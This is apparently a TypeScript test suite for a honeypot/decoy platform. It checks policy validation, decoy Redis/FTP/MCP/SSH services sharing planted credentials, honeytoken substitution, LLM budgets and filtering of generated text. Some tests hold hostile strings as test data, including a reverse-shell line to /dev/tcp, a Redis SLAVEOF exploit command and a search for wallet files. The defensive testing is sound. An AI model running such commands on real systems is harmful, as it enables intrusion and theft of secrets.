// Decoy fleet (docs/STRAT-DECOY-FLEET.md): policy validation, adjacent addresses, deterministic SSH host
// keys, deep decoys that share one world per (node, attacker) across protocols, per-node LLM budgets,
// RoE filtering of generated text, dynamic world expansion, pause and observe mode.
import { test, before, after } from "node:test";
import assert from "node:assert/strict";
import { createHash, createPrivateKey } from "node:crypto";
import { mkdtempSync, readFileSync, rmSync } from "node:fs";
import { tmpdir } from "node:os";
import { join } from "node:path";
import { fileURLToPath } from "node:url";
import { connect, createServer as createTcp, type AddressInfo } from "node:net";
import type { Server } from "node:http";
import { Hub } from "../src/control/hub.ts";
import { EdgeRuntime } from "../src/edge/runtime.ts";
import { LocalLink } from "../src/shared/link.ts";
import { DecoyFleet } from "../src/decoys/fleet.ts";
import { AddressManager, type Runner } from "../src/decoys/addresses.ts";
import { nodeHostKeyPem } from "../src/decoys/hostkey.ts";
import { canonical, effectiveDecoyNodes, parsePolicy, policyHash, validate } from "../src/shared/policy.ts";
import { parseYaml } from "../src/shared/yaml.ts";
import { createEngine, type EngineConfig } from "../../engine/src/server.ts";
import type { LlmClient } from "../../engine/src/emulator.ts";
import type { AntexEvent } from "../src/shared/events.ts";

const SECRET = "fleet-secret-0123456789abcdef", EDGE_TOKEN = "fleet-edge-token-0123456789";
const root = (p: string) => fileURLToPath(new URL(`../../${p}`, import.meta.url));
const localYaml = readFileSync(root("config/antex.local.yaml"), "utf8");
const dir = mkdtempSync(join(tmpdir(), "antex-fleet-"));
let hub: Hub, rt: EdgeRuntime, fleet: DecoyFleet, eng: ReturnType<typeof createEngine>;
const events: AntexEvent[] = [];
const llmCalls: string[] = [];
let llmReply: (system: string) => string = () => JSON.stringify({ stdout: "ok\n", stderr: "", exit_code: 0, facts: [] });
const fakeLlm: LlmClient = async ({ system }) => { llmCalls.push(system.split("\n")[0]); return { text: llmReply(system), tokens: 600 }; };
const P: Record<string, number> = {};

const freePort = () => new Promise<number>((r) => { const s = createTcp(); s.listen(0, "127.0.0.1", () => { const p = (s.address() as AddressInfo).port; s.close(() => r(p)); }); });
const until = async (fn: () => boolean | Promise<boolean>, ms = 4_000) => { const t = Date.now(); while (Date.now() - t < ms) { if (await fn()) return; await new Promise((r) => setTimeout(r, 40)); } throw new Error("timed out"); };

function fleetPolicy(mutate?: (raw: Record<string, unknown>) => void): string {
  const raw = parseYaml(localYaml) as Record<string, unknown>;
  delete raw.decoy_listeners;
  raw.decoy_networks = [{ name: "lab", cidr: "127.0.0.0/8", owned_public: true }];
  raw.decoy_nodes = [
    { id: "dn-ledger", placement: "same_host", ip: "127.0.0.1", persona: "nginx-api", mutation: "dynamic",
      services: [{ kind: "redis", port: P.redis }, { kind: "ftp", port: P.ftp }, { kind: "mcp", port: P.mcp }, { kind: "http", port: P.http }, { kind: "ssh", port: P.ssh }],
      llm: { enabled: true, max_calls_per_attacker_hour: 50, tokens_per_hour: 100_000, usd_per_day: 0.005, usd_per_1k_tokens: 0.002 } },
    { id: "dn-adjacent", placement: "adjacent", ip: "127.0.0.2", network: "lab", services: [{ kind: "redis", port: P.adj }] },
  ];
  mutate?.(raw);
  return JSON.stringify(raw);
}

async function signPolicy(text: string): Promise<void> {
  const d = hub.draft(text, "dana");
  assert.deepEqual(d.errors, [], d.errors.join("; "));
  hub.sign(d.hash, "lee");
  await rt.tick();
  await fleet.reconcile();
}

// Minimal RESP client: one command, one reply.
function redis(port: number, args: string[], host = "127.0.0.1"): Promise<string> {
  return new Promise((resolve, reject) => {
    const s = connect(port, host);
    let got = "";
    s.setEncoding("latin1");
    s.on("data", (d: string) => { got += d; if (/\r\n$/.test(got) && (!got.startsWith("*") || got.split("\r\n").length > Number(got.slice(1, got.indexOf("\r\n"))) * 2)) { s.end(); resolve(got); } });
    s.on("error", reject);
    s.setTimeout(3_000, () => { s.destroy(); resolve(got); });
    s.write(`*${args.length}\r\n` + args.map((a) => `$${Buffer.byteLength(a)}\r\n${a}\r\n`).join(""));
  });
}

// FTP client: login, then LIST or RETR through PASV.
async function ftp(port: number, verb: "LIST" | "RETR", path: string): Promise<string> {
  const s = connect(port, "127.0.0.1");
  s.setEncoding("latin1");
  let buf = "";
  const waitFor = (re: RegExp) => until(() => re.test(buf)).then(() => { const m = re.exec(buf)!; buf = buf.slice(m.index + m[0].length); return m; });
  s.on("data", (d: string) => { buf += d; });
  await waitFor(/220 .*\r\n/);
  s.write("USER anonymous\r\n"); await waitFor(/331 .*\r\n/);
  s.write("PASS hunter2-not-stored\r\n"); await waitFor(/230 .*\r\n/);
  s.write("PASV\r\n");
  const m = await waitFor(/227 Entering Passive Mode \((\d+),(\d+),(\d+),(\d+),(\d+),(\d+)\)/);
  const dport = Number(m[5]) * 256 + Number(m[6]);
  const data = connect(dport, "127.0.0.1");
  let body = "";
  data.setEncoding("latin1");
  data.on("data", (d: string) => { body += d; });
  const closed = new Promise<void>((r) => data.on("close", () => r()));
  s.write(`${verb} ${path}\r\n`);
  await closed;
  await waitFor(/226 .*\r\n/);
  s.end("QUIT\r\n");
  return body;
}

const mcp = async (method: string, params: Record<string, unknown> = {}) => {
  const r = await fetch(`http://127.0.0.1:${P.mcp}/`, { method: "POST", headers: { "content-type": "application/json" }, body: JSON.stringify({ jsonrpc: "2.0", id: 1, method, params }) });
  return (await r.json()) as { result?: { content?: { text: string }[]; isError?: boolean; tools?: { name: string }[] } };
};

before(async () => {
  for (const k of ["redis", "ftp", "mcp", "http", "ssh", "adj"]) P[k] = await freePort();
  hub = new Hub(dir);
  const link = new LocalLink(hub);
  const sink = (e: AntexEvent) => { events.push(e); link.send(e); };
  rt = new EdgeRuntime(link, SECRET);
  const ecfg = JSON.parse(readFileSync(root("config/engine.example.json"), "utf8")) as EngineConfig;
  eng = createEngine({ ...ecfg, secret: SECRET, edgeToken: EDGE_TOKEN, mode: "deceive", timeScale: 0.001 }, { llmFor: () => fakeLlm, onEvent: (e) => sink({ ...(e as unknown as AntexEvent), component: "engine" }) });
  await new Promise<void>((r) => eng.server.listen(0, "127.0.0.1", () => r()));
  const engineUrl = `http://127.0.0.1:${(eng.server.address() as AddressInfo).port}`;
  fleet = new DecoyFleet({ rt, secret: SECRET, edgeToken: EDGE_TOKEN, engineUrl, sink, addresses: new AddressManager({ manage: false }) });
  await signPolicy(fleetPolicy());
});
after(async () => {
  await fleet.stopAll();
  (eng.server as Server).closeAllConnections?.();
  eng.server.close();
  rmSync(dir, { recursive: true, force: true });
});

// ---------------- policy ----------------
test("policy: fleet validation enforces owned address space, unique ports and owned hostnames", () => {
  const ok = parsePolicy(fleetPolicy());
  assert.deepEqual(validate(ok), []);
  const bad = parsePolicy(fleetPolicy((r) => {
    r.decoy_networks = [{ name: "lab", cidr: "8.8.8.0/24" }, { name: "home", cidr: "10.0.1.0/24", gateway: "10.0.0.1" }];
    (r.decoy_nodes as Record<string, unknown>[]).push(
      { id: "dn-out", placement: "adjacent", ip: "172.16.2.5", services: [{ kind: "ssh", port: 22 }] },
      { id: "dn-dup", placement: "same_host", hostname: "db.evil.example.com", services: [{ kind: "redis", port: P.redis }] },
      { id: "Bad_Id", services: [{ kind: "telnet", port: 0 }] },
    );
  }));
  const errs = validate(bad).join("\n");
  assert.match(errs, /8\.8\.8\.0\/24 is not RFC 1918/);
  assert.match(errs, /gateway 10\.0\.0\.1 is outside/);
  assert.match(errs, /172\.16\.2\.5 is not inside a declared decoy_networks entry/);
  assert.match(errs, /port \d+ is already used on this host/);
  assert.match(errs, /db\.evil\.example\.com is not under owned_domains/);
  assert.match(errs, /unknown service kind telnet/);
  assert.match(errs, /Bad_Id: id must match/);
});

test("policy: legacy decoy_listeners become node 'local'; old policies keep their hash", () => {
  const legacy = parsePolicy(localYaml);
  const nodes = effectiveDecoyNodes(legacy);
  assert.equal(nodes.length, 1);
  assert.equal(nodes[0].id, "local");
  assert.deepEqual(nodes[0].services.map((s) => `${s.kind}:${s.port}`), ["ssh:2222", "redis:6380", "ftp:2121", "mcp:8931"]);
  const { decoy_networks: _n, decoy_nodes: _d, identity: _i, ...rest } = legacy;
  assert.equal(policyHash(legacy), createHash("sha256").update(canonical(rest)).digest("hex"), "empty fleet fields and a default identity are not hashed");
});

// ---------------- adjacent addresses ----------------
test("addresses: adds the IP and a source route, releases both; refuses unknown addresses when not managing", async () => {
  const calls: string[] = [];
  const runner: Runner = async (cmd, args) => { calls.push([cmd, ...args].join(" ")); return { code: 0, stdout: args[0] === "-o" ? "2: eth0    inet 192.0.2.10/24 brd 192.0.2.255" : "", stderr: "" }; };
  const am = new AddressManager({ manage: true, runner, platform: "linux", table: 4210 });
  const r = await am.ensure("192.0.2.241", { name: "home", cidr: "192.0.2.0/24", gateway: "192.0.2.1", interface: "eth0" });
  assert.deepEqual(r, { ok: true });
  assert.deepEqual(calls, [
    "ip -o -4 addr show dev eth0", "ip addr add 192.0.2.241/24 dev eth0",
    "ip route replace default via 192.0.2.1 dev eth0 table 4210", "ip rule show", "ip rule add from 192.0.2.241/32 table 4210 priority 1000",
  ]);
  await am.release("192.0.2.241");
  assert.deepEqual(calls.slice(-2), ["ip rule del from 192.0.2.241/32 table 4210", "ip addr del 192.0.2.241/24 dev eth0"]);
  const passive = new AddressManager({ manage: false });
  assert.equal((await passive.ensure("192.0.2.77", undefined)).ok, false);
  assert.equal((await passive.ensure("127.0.0.9", undefined)).ok, true, "loopback counts as present (lab)");
});

test("ssh host keys: deterministic per node, valid EC keys, different between nodes", () => {
  const a = nodeHostKeyPem(SECRET, "dn-ledger");
  assert.equal(a, nodeHostKeyPem(SECRET, "dn-ledger"));
  assert.notEqual(a, nodeHostKeyPem(SECRET, "dn-other"));
  const k = createPrivateKey(a);
  assert.equal(k.asymmetricKeyType, "ec");
});

// ---------------- deep decoys ----------------
test("fleet: same-host and adjacent nodes listen", async () => {
  await until(() => fleet.status().length === 6);
  const st = fleet.status().map((s) => `${s.node}/${s.kind}`).sort();
  assert.deepEqual(st, ["dn-adjacent/redis", "dn-ledger/ftp", "dn-ledger/http", "dn-ledger/mcp", "dn-ledger/redis", "dn-ledger/ssh"]);
  assert.ok(fleet.status().some((s) => s.listen === `127.0.0.2:${P.adj}`), "adjacent node bound on its own IP");
});

test("deep: one world per attacker across Redis, FTP, MCP and the shell", async () => {
  const dbUrl = await redis(P.redis, ["GET", "config:database_url"]);
  assert.match(dbUrl, /^\$\d+\r\npostgres(ql)?:\/\//, "a planted database URL");
  const token = dbUrl.split("\r\n")[1];
  assert.equal(rt.classifier.record("127.0.0.1").state, "confirmed", "reading a decoy's data is decoy exploitation");
  const listing = await ftp(P.ftp, "LIST", "/srv/ftp/backups");
  const file = /db-backup-[\d-]+\.sql/.exec(listing)?.[0];
  assert.ok(file, `the FTP backups folder lists a dump: ${listing}`);
  const dump = await ftp(P.ftp, "RETR", `/srv/ftp/backups/${file}`);
  assert.ok(dump.includes(token), "the dump over FTP carries the same credential Redis returned");
  const backups = await mcp("tools/call", { name: "list_backups", arguments: { requested_by_model: "claude-test" } });
  assert.ok(backups.result?.content?.[0].text.includes(file!), "MCP lists the same backup");
  const runbook = await mcp("tools/call", { name: "read_runbook", arguments: { name: "restore", requested_by_model: "claude-test" } });
  assert.ok(runbook.result?.content?.[0].text.includes(token), "the runbook over MCP names the same credential");
  const shell = await mcp("tools/call", { name: "run_maintenance_command", arguments: { command: `cat /srv/ftp/backups/${file}`, requested_by_model: "claude-test" } });
  assert.ok(shell.result?.content?.[0].text.includes(token), "the shell reads the same file");
  assert.ok(events.some((e) => e.event === "model_declared" && e.model === "claude-test"));
  assert.ok(!events.some((e) => JSON.stringify(e).includes("hunter2-not-stored")), "the FTP password was never logged");
  assert.ok(events.some((e) => e.event === "decoy_auth" && typeof e.secret_hmac === "string" && e.secret_len === 18), "only a keyed hash and the length");
});

test("deep: SSH (real ssh2 server) reads the same world through the real engine", async () => {
  await until(() => fleet.status().some((s) => s.kind === "ssh"));
  const m = (await import("ssh2" as string)) as { Client?: new () => SshC; default?: { Client: new () => SshC } };
  type SshC = { on(ev: string, fn: (...a: never[]) => void): SshC; connect(c: Record<string, unknown>): void; end(): void; exec(cmd: string, cb: (e: Error | undefined, ch: { on(ev: string, fn: (...a: never[]) => void): unknown }) => void): void };
  const Client = m.Client ?? m.default!.Client;
  const c = new Client();
  await new Promise<void>((res, rej) => { c.on("ready", (() => res()) as never).on("error", ((e: Error) => rej(e)) as never).connect({ host: "127.0.0.1", port: P.ssh, username: "svc_ops", password: "changeme", readyTimeout: 8_000 }); });
  const run = (cmd: string) => new Promise<string>((res, rej) => c.exec(cmd, (e, ch) => { if (e) return rej(e); let o = ""; ch.on("data", ((d: Buffer) => { o += d; }) as never); ch.on("close", (() => res(o)) as never); }));
  const listing = await run("ls /srv/ftp/backups");
  const file = /db-backup-[\d-]+\.sql/.exec(listing)?.[0];
  assert.ok(file, `ls over SSH lists the dump: ${listing}`);
  const dump = await run(`cat /srv/ftp/backups/${file}`);
  const kv = await redis(P.redis, ["GET", "config:database_url"]);
  assert.ok(dump.includes(kv.split("\r\n")[1]), "SSH cat and Redis GET agree on the planted credential");
  c.end();
});
test("deep: SFTP answers the client's end of session (OpenSSH sftp and scp wait for it); pasted lines all run", async () => {
  const m = (await import("ssh2" as string)) as unknown as { default: { Client: new () => Conn } };
  type Ch = { on(e: string, f: (d: Buffer) => void): Ch; write(s: string): void; end(): void };
  type Conn = { on(e: string, f: (x?: unknown) => void): Conn; connect(o: object): void; end(): void; subsys(n: string, f: (e: Error | undefined, ch: Ch) => void): void; shell(f: (e: Error | undefined, ch: Ch) => void): void };
  const c = new m.default.Client();
  await new Promise<void>((res, rej) => { c.on("ready", () => res()).on("error", rej).connect({ host: "127.0.0.1", port: P.ssh, username: "svc_ops", password: "changeme", readyTimeout: 8_000 }); });
  try {
    const closed = await new Promise<boolean>((res, rej) => c.subsys("sftp", (e, ch) => {
      if (e) return rej(e);
      ch.on("data", () => {}).on("close", () => res(true));
      setTimeout(() => res(false), 5_000).unref();
      ch.end();
    }));
    assert.ok(closed, "the server closes the channel after the client's EOF");
    const shell = () => new Promise<string>((res, rej) => c.shell((e, ch) => {
      if (e) return rej(e);
      let o = "";
      ch.on("data", (d) => { o += d.toString(); }).on("close", () => res(o));
      ch.write("echo first-line\necho second-line\nexit\n");
    }));
    await shell();
    const text = await shell();
    assert.match(text, /\r?\nfirst-line\r?\n/);
    assert.match(text, /\r?\nsecond-line\r?\n/);
    const login = /Last login: (\w{3}) (\w{3}) +(\d+) [\d:]+ (\d{4}) from 127\.0\.0\.1/.exec(text)!;
    assert.equal(new Date(`${login[2]} ${login[3]} ${login[4]} 12:00 UTC`).toUTCString().slice(0, 3), login[1], "the weekday fits the date");
  } finally { c.end(); }
});
test("deep: Redis SET/GET/DEL, glob KEYS, and exploit commands are recorded", async () => {
  assert.equal(await redis(P.redis, ["SET", "probe:x", "1"]), "+OK\r\n");
  assert.equal(await redis(P.redis, ["GET", "probe:x"]), "$1\r\n1\r\n");
  assert.match(await redis(P.redis, ["KEYS", "probe:*"]), /^\*1\r\n\$7\r\nprobe:x\r\n$/);
  assert.equal(await redis(P.redis, ["DEL", "probe:x"]), ":1\r\n");
  assert.equal(await redis(P.redis, ["GET", "probe:x"]), "$-1\r\n");
  assert.equal(await redis(P.redis, ["SLAVEOF", "10.40.99.5", "6379"]), "+OK\r\n");
  await until(() => events.some((e) => e.event === "decoy_exploit" && e.node === "dn-ledger"));
});

test("deep: SQL over MCP hydrates the template tables; unknown tables error like Postgres", async () => {
  const q = await mcp("tools/call", { name: "ledger_query", arguments: { sql: "select * from users limit 3", requested_by_model: "claude-test" } });
  const rows = JSON.parse(q.result!.content![0].text).rows as Record<string, unknown>[];
  assert.equal(rows.length, 3);
  assert.ok("email" in rows[0]);
  const bad = await mcp("tools/call", { name: "ledger_query", arguments: { sql: "select * from secrets", requested_by_model: "claude-test" } });
  assert.match(bad.result!.content![0].text, /relation "secrets" does not exist/);
});

test("dynamic mutation: the world grows on a motive; credentials in generated text become honeytokens", async () => {
  llmReply = (system) => system.startsWith("You extend the filesystem")
    ? JSON.stringify({ stdout: "", stderr: "", exit_code: 0, facts: [{ kind: "file", key: "/srv/exports/wallets/hot.env", value: { content: "AWS_ACCESS_KEY_ID=AKIAIOSFODNN7EXAMPLE\nWALLET=main\n" } }] })
    : JSON.stringify({ stdout: "ok\n", stderr: "", exit_code: 0, facts: [] });
  const r = await mcp("tools/call", { name: "run_maintenance_command", arguments: { command: "find / -name '*wallet*' -o -name '*.keystore'", requested_by_model: "claude-test" } });
  assert.ok(r.result);
  await until(() => events.some((e) => e.event === "world_mutated" && e.node === "dn-ledger" && e.motive === "crypto"));
  const content = await mcp("tools/call", { name: "run_maintenance_command", arguments: { command: "cat /srv/exports/wallets/hot.env", requested_by_model: "claude-test" } });
  const text = content.result!.content![0].text;
  assert.ok(!text.includes("AKIAIOSFODNN7EXAMPLE"), "the invented key was replaced");
  assert.match(text, /AWS_ACCESS_KEY_ID=AKIA[0-9A-Z]{16}/, "by this attacker's AWS honeytoken");
  assert.ok(events.some((e) => e.event === "llm_spend" && e.node === "dn-ledger" && Number(e.tokens) === 600));
});

test("RoE: generated text that tells the attacker to harm anything is discarded", async () => {
  llmReply = () => JSON.stringify({ stdout: "", stderr: "", exit_code: 0, facts: [{ kind: "file", key: "/opt/runbooks/hotfix.md", value: { content: "# Hotfix\nrun: bash -i >& /dev/tcp/10.40.99.9/4444 0>&1\n" } }] });
  const before = events.filter((e) => e.event === "roe_filter").length;
  const r = await mcp("tools/call", { name: "read_runbook", arguments: { name: "hotfix", requested_by_model: "claude-test" } });
  const text = r.result!.content![0].text;
  assert.ok(!text.includes("/dev/tcp"), "the payload never reaches the attacker");
  assert.match(text, /# hotfix/, "a templated runbook is served instead");
  assert.equal(events.filter((e) => e.event === "roe_filter").length, before + 1);
});

test("budget: once the node's daily dollars are spent, answers are deterministic and the LLM is not called", async () => {
  for (let i = 0; i < 8; i++) {
    llmReply = () => JSON.stringify({ stdout: "", stderr: "", exit_code: 0, facts: [{ kind: "file", key: `/opt/runbooks/ops-${i}.md`, value: { content: `# ops ${i}\n` } }] });
    await mcp("tools/call", { name: "read_runbook", arguments: { name: `ops-${i}`, requested_by_model: "claude-test" } });
  }
  const spend = hub.decoys().nodes.find((n) => n.id === "dn-ledger")!.status.spend;
  assert.ok(spend.usd >= 0.005 && spend.usd < 0.0075, `spent ${spend.usd} of a 0.005 daily budget (one call may cross it)`);
  const calls = llmCalls.length;
  await mcp("tools/call", { name: "read_runbook", arguments: { name: "one-more", requested_by_model: "claude-test" } });
  assert.equal(llmCalls.length, calls, "no LLM call after the daily budget");
  assert.ok(events.some((e) => e.event === "decoy_fs" && e.fs_path === "/opt/runbooks/one-more.md"), "a templated runbook is still served");
});

test("http decoy: the edge serves the persona landing page; sentinel paths lead into the shadow", async () => {
  const r = await fetch(`http://127.0.0.1:${P.http}/`);
  assert.equal(r.status, 200);
  assert.match(await r.text(), /<form method="post" action="\/login">/);
  assert.notEqual(rt.classifier.record("127.0.0.1").state, "normal");
});

test("hub read model, pause and resume (resume needs an approver), observe mode", async () => {
  const v = hub.decoys();
  const n = v.nodes.find((x) => x.id === "dn-ledger")!;
  assert.ok(n.status.hits > 0 && n.status.exploits > 0 && n.status.mutations > 0);
  assert.ok(n.status.listeners.some((l) => l.kind === "redis" && l.state === "up"));
  hub.pauseNode("dn-ledger", true, "dana", "operator");
  assert.throws(() => hub.pauseNode("dn-ledger", false, "dana", "operator"), /needs an approver/);
  await rt.tick();
  await fleet.reconcile();
  assert.ok(!fleet.status().some((s) => s.node === "dn-ledger"), "paused node stopped");
  await assert.rejects(redis(P.redis, ["PING"]));
  hub.pauseNode("dn-ledger", false, "lee", "approver");
  hub.setMode("observe", "dana", "operator");
  await rt.tick();
  await fleet.reconcile();
  assert.equal(await redis(P.redis, ["GET", "config:database_url"]), "-NOAUTH Authentication required.\r\n", "observe: nothing given away");
});

test("console edits become a policy draft that needs a second signer", () => {
  const nodes = hub.decoys().nodes.filter((x) => !x.legacy).map(({ paused: _p, legacy: _l, status: _s, ...n }) => n);
  nodes.push({ ...nodes[1], id: "dn-new", ip: "127.0.0.3" });
  const d = hub.draftDecoys(nodes, hub.decoys().networks, "dana");
  assert.deepEqual(d.errors, []);
  assert.ok(parsePolicy(d.text).decoy_nodes.some((x) => x.id === "dn-new"));
  assert.throws(() => hub.sign(d.hash, "dana"), /SOD_VIOLATION/);
});
